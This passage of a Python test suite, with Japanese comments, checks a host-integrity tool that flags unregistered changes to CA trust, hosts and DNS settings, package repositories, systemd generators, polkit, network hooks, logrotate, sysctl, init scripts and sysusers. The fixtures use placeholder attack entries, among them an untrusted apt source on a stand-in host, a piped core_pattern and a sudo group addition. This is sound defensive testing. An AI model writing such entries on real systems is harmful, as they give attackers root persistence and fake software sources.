            os.remove(os.path.join(parts, "98empty.sh"))
            pathlib.Path(conf).write_text(
                base.replace("EDITOR=vi", "EDITOR=evil-marker"),
                encoding="utf-8")
            findings = check(baseline_path, etc)
            self.assertEqual(findings[0].count, 1)
            os.remove(conf)
            self.assertEqual(check(baseline_path, etc), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(conf)
            findings = check(baseline_path, etc)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SYSTEM-SHELL-STARTUP-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, etc), [])
            for rule_id in (
                    "R-ORINA-SYSTEM-SHELL-STARTUP-NEW",
                    "R-ORINA-SYSTEM-SHELL-STARTUP-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_ca_trust_unregistered(self):
        # ローカルCA証明書の追加・空ファイル追加・選択設定の
        # 書き換えは偽サイト信頼の足場として boundary。
        # 登録済みだけ、コメント変更、拾われない拡張子
        # (.dpkg-old) の追加、減った分、登録が無い旧
        # baseline は沈黙、FIFO は UNKNOWN、名前・中身は
        # 所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            certs = os.path.join(
                root, "usr", "local", "share",
                "ca-certificates")
            etc = os.path.join(root, "etc")
            os.makedirs(certs)
            os.makedirs(etc)
            conf = os.path.join(etc, "ca-certificates.conf")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_ca_trust": hashes}, f)

            base = "# comment\nmozilla/Example_CA.crt\n"
            check = orina_patrol.check_ca_trust
            pathlib.Path(conf).write_text(base, encoding="utf-8")
            write_baseline(guardian.ca_trust_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            pathlib.Path(conf).write_text(
                base.replace("# comment", "# other"),
                encoding="utf-8")
            pathlib.Path(os.path.join(
                certs, "evil-marker.crt.dpkg-old")).write_text(
                "evil-marker\n", encoding="utf-8")
            self.assertEqual(check(baseline_path, root), [])
            pathlib.Path(os.path.join(
                certs, "evil-marker.crt")).write_text(
                "evil-marker\n", encoding="utf-8")
            pathlib.Path(os.path.join(
                certs, "empty.crt")).write_text(
                "", encoding="utf-8")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-CA-TRUST-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(os.path.join(certs, "evil-marker.crt"))
            os.remove(os.path.join(certs, "empty.crt"))
            pathlib.Path(conf).write_text(
                base.replace("Example_CA", "evil-marker"),
                encoding="utf-8")
            findings = check(baseline_path, root)
            self.assertEqual(findings[0].count, 1)
            os.remove(conf)
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(conf)
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-CA-TRUST-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in ("R-ORINA-CA-TRUST-NEW",
                            "R-ORINA-CA-TRUST-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)


    def test_name_resolution_unregistered(self):
        # hosts への行追加・空の resolved.conf.d 追加・
        # resolv.conf の書き換えは偽の接続先への誘導として
        # boundary。登録済みだけ、コメント (行頭・行末)
        # 変更、拾われない拡張子の追加、減った分、登録が
        # 無い旧 baseline は沈黙、FIFO は UNKNOWN、
        # 名前・アドレスは所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            etc = os.path.join(root, "etc")
            drop = os.path.join(etc, "systemd",
                                "resolved.conf.d")
            os.makedirs(drop)
            hosts = os.path.join(etc, "hosts")
            resolv = os.path.join(etc, "resolv.conf")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_name_resolution": hashes}, f)

            base_hosts = ("# comment\n"
                          "127.0.0.1 localhost # local\n")
            base_resolv = "; comment\nnameserver 192.0.2.1\n"
            check = orina_patrol.check_name_resolution
            pathlib.Path(hosts).write_text(
                base_hosts, encoding="utf-8")
            pathlib.Path(resolv).write_text(
                base_resolv, encoding="utf-8")
            write_baseline(
                guardian.name_resolution_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            pathlib.Path(hosts).write_text(
                base_hosts.replace("# comment", "# other")
                .replace("# local", "# changed"),
                encoding="utf-8")
            pathlib.Path(os.path.join(
                drop, "evil-marker.conf.dpkg-old")).write_text(
                "[Resolve]\nDNS=192.0.2.99\n",
                encoding="utf-8")
            self.assertEqual(check(baseline_path, root), [])
            pathlib.Path(hosts).write_text(
                base_hosts
                + "192.0.2.99 evil-marker.example\n",
                encoding="utf-8")
            pathlib.Path(os.path.join(
                drop, "empty.conf")).write_text(
                "", encoding="utf-8")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-NAME-RESOLUTION-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            pathlib.Path(hosts).write_text(
                base_hosts, encoding="utf-8")
            os.remove(os.path.join(drop, "empty.conf"))
            pathlib.Path(resolv).write_text(
                base_resolv.replace("192.0.2.1",
                                    "192.0.2.99"),
                encoding="utf-8")
            findings = check(baseline_path, root)
            self.assertEqual(findings[0].count, 1)
            os.remove(resolv)
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(resolv)
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-NAME-RESOLUTION-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in ("R-ORINA-NAME-RESOLUTION-NEW",
                            "R-ORINA-NAME-RESOLUTION-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)


    def test_system_package_repos_unregistered(self):
        # apt sources への行追加・空の .repo 追加・取得先
        # URI の書き換えは偽パッケージの導入経路として
        # boundary。登録済みだけ、コメント (行頭・行末)
        # 変更、拾われない拡張子の追加、減った分、登録が
        # 無い旧 baseline は沈黙、FIFO は UNKNOWN、
        # URI・名前は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            apt_d = os.path.join(
                root, "etc", "apt", "sources.list.d")
            yum_d = os.path.join(root, "etc", "yum.repos.d")
            os.makedirs(apt_d)
            os.makedirs(yum_d)
            sources = os.path.join(
                root, "etc", "apt", "sources.list")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_system_package_repos": hashes},
                        f)

            base = ("# comment\n"
                    "deb https://example.invalid/ubuntu "
                    "stable main # local\n")
            check = orina_patrol.check_system_package_repos
            pathlib.Path(sources).write_text(
                base, encoding="utf-8")
            write_baseline(
                guardian.system_package_repos_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            pathlib.Path(sources).write_text(
                base.replace("# comment", "# other")
                .replace("# local", "# changed"),
                encoding="utf-8")
            pathlib.Path(os.path.join(
                apt_d, "evil-marker.list.dpkg-old")).write_text(
                "deb https://evil-marker.invalid/ stable "
                "main\n", encoding="utf-8")
            self.assertEqual(check(baseline_path, root), [])
            pathlib.Path(sources).write_text(
                base + "deb [trusted=yes] "
                "https://evil-marker.invalid/ stable main\n",
                encoding="utf-8")
            pathlib.Path(os.path.join(
                yum_d, "empty.repo")).write_text(
                "", encoding="utf-8")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SYSTEM-PACKAGE-REPOS-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            pathlib.Path(sources).write_text(
                base, encoding="utf-8")
            os.remove(os.path.join(yum_d, "empty.repo"))
            pathlib.Path(sources).write_text(
                base.replace("example.invalid",
                             "evil-marker.invalid"),
                encoding="utf-8")
            findings = check(baseline_path, root)
            self.assertEqual(findings[0].count, 1)
            os.remove(sources)
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(sources)
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SYSTEM-PACKAGE-REPOS-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-SYSTEM-PACKAGE-REPOS-NEW",
                    "R-ORINA-SYSTEM-PACKAGE-REPOS-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)


    def test_system_generators_unregistered(self):
        # /etc/systemd の system-generators への実行ファイル
        # 追加・既存の書き換えは root 実行の永続化として
        # boundary。登録済みだけ、実行ビットの無い追加、
        # 減った分、登録が無い旧 baseline は沈黙、FIFO は
        # UNKNOWN、名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            gen_d = os.path.join(
                root, "etc", "systemd", "system-generators")
            env_d = os.path.join(
                root, "usr", "local", "lib", "systemd",
                "system-environment-generators")
            os.makedirs(gen_d)
            os.makedirs(env_d)
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_system_generators": hashes},
                        f)

            def write_exec(path, text):
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                os.chmod(path, 0o755)

            known_gen = os.path.join(gen_d, "known-gen")
            write_exec(known_gen, "#!/bin/sh\ntrue\n")
            check = orina_patrol.check_system_generators
            write_baseline(
                guardian.system_generators_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            pathlib.Path(os.path.join(
                gen_d, "not-exec")).write_text(
                "evil-marker\n", encoding="utf-8")
            self.assertEqual(check(baseline_path, root), [])
            write_exec(os.path.join(env_d, "evil-marker-gen"),
                       "#!/bin/sh\nevil-marker\n")
            write_exec(known_gen, "#!/bin/sh\nevil-marker\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SYSTEM-GENERATORS-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(os.path.join(env_d, "evil-marker-gen"))
            write_exec(known_gen, "#!/bin/sh\ntrue\n")
            self.assertEqual(check(baseline_path, root), [])
            os.remove(known_gen)
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(gen_d, "fifo-gen"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SYSTEM-GENERATORS-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-SYSTEM-GENERATORS-NEW",
                    "R-ORINA-SYSTEM-GENERATORS-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)


    def test_polkit_rules_unregistered(self):
        # /etc/polkit-1/rules.d へのルール追加・既存の
        # 書き換え・旧形式 .pkla 追加は特権操作の認証素通し
        # として boundary。登録済みだけ、拾われない拡張子、
        # 減った分、登録が無い旧 baseline は沈黙、FIFO は
        # UNKNOWN、名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            rules_d = os.path.join(
                root, "etc", "polkit-1", "rules.d")
            pkla_d = os.path.join(
                root, "etc", "polkit-1", "localauthority",
                "50-local.d")
            os.makedirs(rules_d)
            os.makedirs(pkla_d)
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_polkit_rules": hashes}, f)

            known_rule = os.path.join(rules_d, "known.rules")
            pathlib.Path(known_rule).write_text(
                "polkit.addRule(function() {});\n",
                encoding="utf-8")
            check = orina_patrol.check_polkit_rules
            write_baseline(guardian.polkit_rules_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            pathlib.Path(os.path.join(
                rules_d, "not-picked.rules.bak")).write_text(
                "evil-marker\n", encoding="utf-8")
            self.assertEqual(check(baseline_path, root), [])
            pathlib.Path(os.path.join(
                rules_d, "evil-marker.rules")).write_text(
                "evil-marker\n", encoding="utf-8")
            pathlib.Path(known_rule).write_text(
                "evil-marker\n", encoding="utf-8")
            pathlib.Path(os.path.join(
                pkla_d, "evil-marker.pkla")).write_text(
                "evil-marker\n", encoding="utf-8")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-POLKIT-RULES-NEW"])
            self.assertEqual(findings[0].count, 3)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(os.path.join(
                rules_d, "evil-marker.rules"))
            os.remove(os.path.join(
                pkla_d, "evil-marker.pkla"))
            pathlib.Path(known_rule).write_text(
                "polkit.addRule(function() {});\n",
                encoding="utf-8")
            self.assertEqual(check(baseline_path, root), [])
            os.remove(known_rule)
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(rules_d, "fifo.rules"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-POLKIT-RULES-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-POLKIT-RULES-NEW",
                    "R-ORINA-POLKIT-RULES-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)


    def test_network_hooks_unregistered(self):
        # NetworkManager dispatcher・ifupdown・dhclient の
        # フック追加・既存の書き換えは接続時に root で
        # 走る足場として boundary。登録済みだけ、拾われ
        # ない形 (実行権限なし・run-parts 名前規則外・
        # 控え)、減った分、登録が無い旧 baseline は沈黙、
        # FIFO は UNKNOWN、名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            dispatcher = os.path.join(
                root, "etc", "NetworkManager", "dispatcher.d")
            if_up = os.path.join(
                root, "etc", "network", "if-up.d")
            dhcp = os.path.join(
                root, "etc", "dhcp",
                "dhclient-exit-hooks.d")
            for d in (dispatcher, if_up, dhcp):
                os.makedirs(d)
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_network_hooks": hashes}, f)

            def hook(directory, name, text, executable=True):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                os.chmod(path, 0o755 if executable else 0o644)
                return path

            known = hook(dispatcher, "known", "#!/bin/sh\n")
            check = orina_patrol.check_network_hooks
            write_baseline(guardian.network_hooks_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            hook(dispatcher, "not-exec", "evil-marker\n",
                 executable=False)
            hook(if_up, "not.picked", "evil-marker\n")
            hook(dispatcher, "old.bak", "evil-marker\n")
            self.assertEqual(check(baseline_path, root), [])
            hook(dispatcher, "evil-marker", "evil-marker\n")
            hook(dispatcher, "known",
                 "evil-marker\n")
            # dhclient フックは実行権限なしでも読み込まれる
            hook(dhcp, "evil-marker", "evil-marker\n",
                 executable=False)
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-NETWORK-HOOKS-NEW"])
            self.assertEqual(findings[0].count, 3)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(os.path.join(dispatcher, "evil-marker"))
            os.remove(os.path.join(dhcp, "evil-marker"))
            hook(dispatcher, "known", "#!/bin/sh\n")
            self.assertEqual(check(baseline_path, root), [])
            os.remove(known)
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(dispatcher, "fifo-hook"))
            os.chmod(os.path.join(dispatcher, "fifo-hook"),
                     0o755)
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-NETWORK-HOOKS-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-NETWORK-HOOKS-NEW",
                    "R-ORINA-NETWORK-HOOKS-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_logrotate_config_unregistered(self):
        # logrotate.d への postrotate 追加・既存の書き換えは
        # ローテーション時に root で走る足場として boundary。
        # 登録済みだけ、コメント・空行、読み飛ばされる控え、
        # 減った分、登録が無い旧 baseline は沈黙、FIFO は
        # UNKNOWN、名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            drop = os.path.join(root, "etc", "logrotate.d")
            os.makedirs(drop)
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_logrotate_config": hashes}, f)

            def conf(name, text):
                path = os.path.join(drop, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path

            known = conf("known", "/var/log/app.log {\n"
                                  "    weekly\n}\n")
            check = orina_patrol.check_logrotate_config
            write_baseline(
                guardian.logrotate_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            conf("known", "# comment\n\n/var/log/app.log {\n"
                          "    weekly\n}\n")
            conf("old.dpkg-old", "evil-marker\n")
            conf("off.disabled", "evil-marker\n")
            self.assertEqual(check(baseline_path, root), [])
            conf("evil-marker",
                 "/var/log/x.log {\n    postrotate\n"
                 "        evil-marker\n    endscript\n}\n")
            conf("known", "/var/log/app.log {\n"
                          "    daily\n}\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-LOGROTATE-CONFIG-NEW"])
            # 追加5行 + 書き換え1行
            self.assertEqual(findings[0].count, 6)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(os.path.join(drop, "evil-marker"))
            conf("known", "/var/log/app.log {\n"
                          "    weekly\n}\n")
            self.assertEqual(check(baseline_path, root), [])
            os.remove(known)
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(drop, "fifo-conf"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-LOGROTATE-CONFIG-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-LOGROTATE-CONFIG-NEW",
                    "R-ORINA-LOGROTATE-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_sysctl_config_unregistered(self):
        # sysctl.d への core_pattern 追加・既存の書き換えは
        # root 実行の足場として boundary。登録済みだけ、
        # コメント (#・;)・空行、.conf でないファイル、同名で
        # 覆われた低い側、減った分、登録が無い旧 baseline は
        # 沈黙、FIFO は UNKNOWN、名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            drop = os.path.join(root, "etc", "sysctl.d")
            run_drop = os.path.join(root, "run", "sysctl.d")
            os.makedirs(drop)
            os.makedirs(run_drop)
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_sysctl_config": hashes}, f)

            def conf(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path

            known = conf(drop, "10-known.conf",
                         "kernel.hostname = known\n")
            check = orina_patrol.check_sysctl_config
            write_baseline(
                guardian.sysctl_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            conf(drop, "10-known.conf",
                 "# comment\n; comment\n\n"
                 "kernel.hostname = known\n")
            conf(drop, "evil-marker.bak", "evil-marker\n")
            conf(run_drop, "10-known.conf",
                 "kernel.core_pattern = |evil-marker\n")
            self.assertEqual(check(baseline_path, root), [])
            conf(drop, "99-evil-marker.conf",
                 "kernel.core_pattern = |evil-marker\n")
            conf(drop, "10-known.conf",
                 "kernel.hostname = changed\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SYSCTL-CONFIG-NEW"])
            # 追加1行 + 書き換え1行
            self.assertEqual(findings[0].count, 2)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(os.path.join(
                drop, "99-evil-marker.conf"))
            conf(drop, "10-known.conf",
                 "kernel.hostname = known\n")
            self.assertEqual(check(baseline_path, root), [])
            os.remove(known)
            # 覆いが外れた run 側の行が初めて見えて鳴る
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SYSCTL-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 1)
            os.remove(os.path.join(
                run_drop, "10-known.conf"))
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(drop, "fifo.conf"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SYSCTL-CONFIG-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-SYSCTL-CONFIG-NEW",
                    "R-ORINA-SYSCTL-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_sysv_init_unregistered(self):
        # init.d への実行スクリプト追加・既存の書き換え・
        # rc*.d への S リンク追加は起動時 root 実行として
        # boundary。登録済みだけ、実行権限なし、控えの
        # 接尾辞、S/K で始まらない rc 名前、減った分、
        # 登録が無い旧 baseline は沈黙、FIFO は UNKNOWN、
        # 名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            init_d = os.path.join(root, "etc", "init.d")
            rc2 = os.path.join(root, "etc", "rc2.d")
            os.makedirs(init_d)
            os.makedirs(rc2)
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_sysv_init": hashes}, f)

            def script(directory, name, text, executable=True):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                os.chmod(path, 0o755 if executable else 0o644)
                return path

            known = script(init_d, "known", "#!/bin/sh\ntrue\n")
            os.symlink("../init.d/known",
                       os.path.join(rc2, "S01known"))
            check = orina_patrol.check_sysv_init
            write_baseline(guardian.sysv_init_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            script(init_d, "not-exec", "evil-marker\n",
                   executable=False)
            script(init_d, "evil-marker.bak", "evil-marker\n")
            os.symlink("../init.d/known",
                       os.path.join(rc2, "README"))
            self.assertEqual(check(baseline_path, root), [])
            script(init_d, "evil-marker", "#!/bin/sh\nevil\n")
            script(init_d, "known", "#!/bin/sh\nchanged\n")
            os.symlink("../init.d/evil-marker",
                       os.path.join(rc2, "S99evil-marker"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SYSV-INIT-NEW"])
            # スクリプト追加 + 書き換え + S リンク追加
            self.assertEqual(findings[0].count, 3)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(os.path.join(init_d, "evil-marker"))
            os.remove(os.path.join(rc2, "S99evil-marker"))
            script(init_d, "known", "#!/bin/sh\ntrue\n")
            self.assertEqual(check(baseline_path, root), [])
            os.remove(known)
            os.remove(os.path.join(rc2, "S01known"))
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(init_d, "fifo"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SYSV-INIT-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-SYSV-INIT-NEW",
                    "R-ORINA-SYSV-INIT-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_tmpfiles_sysusers_unregistered(self):
        # tmpfiles.d への行追加・既存の書き換え・sysusers.d
        # へのアカウント行追加は起動時 root 実行として
        # boundary。登録済みだけ、コメント追加、.conf でない
        # ファイル、同名で覆われた低い側、減った分、登録が
        # 無い旧 baseline は沈黙し、覆いが外れて低い側が
        # 見えたら鳴る。FIFO は UNKNOWN、名前・中身は所見へ
        # 残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            tmpfiles = os.path.join(root, "etc", "tmpfiles.d")
            run_tmpfiles = os.path.join(
                root, "run", "tmpfiles.d")
            sysusers = os.path.join(root, "etc", "sysusers.d")
            for directory in (tmpfiles, run_tmpfiles, sysusers):
                os.makedirs(directory)
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_tmpfiles_sysusers": hashes}, f)

            def conf(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path

            known = conf(tmpfiles, "known.conf",
                         "d /run/known 0755 root root -\n")
            conf(sysusers, "known.conf",
                 "u known - \"known\" -\n")
            # 同名で覆われた低い側は効かないため沈黙する
            conf(run_tmpfiles, "known.conf",
                 "d /run/evil-marker 0777 root root -\n")
            check = orina_patrol.check_tmpfiles_sysusers
            write_baseline(
                guardian.tmpfiles_sysusers_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            conf(tmpfiles, "known.conf",
                 "# evil-marker\n"
                 "d /run/known 0755 root root -\n")
            conf(tmpfiles, "evil-marker.bak",
                 "d /run/evil-marker 0777 root root -\n")
            self.assertEqual(check(baseline_path, root), [])
            conf(tmpfiles, "evil-marker.conf",
                 "L+ /run/evil-marker - - - - /tmp/evil\n")
            conf(tmpfiles, "known.conf",
                 "d /run/known 0777 root root -\n")
            conf(sysusers, "evil-marker.conf",
                 "m evil-marker sudo\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-TMPFILES-SYSUSERS-NEW"])
            # tmpfiles 追加 + 書き換え + sysusers 追加
            self.assertEqual(findings[0].count, 3)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(os.path.join(
                tmpfiles, "evil-marker.conf"))
            os.remove(os.path.join(
                sysusers, "evil-marker.conf"))
            conf(tmpfiles, "known.conf",
                 "d /run/known 0755 root root -\n")
            self.assertEqual(check(baseline_path, root), [])
            # 覆いが外れて低い側が見えたら未登録として鳴る
            os.remove(known)
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-TMPFILES-SYSUSERS-NEW"])
            self.assertEqual(findings[0].count, 1)
            os.remove(os.path.join(
                run_tmpfiles, "known.conf"))
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(tmpfiles, "fifo.conf"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-TMPFILES-SYSUSERS-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
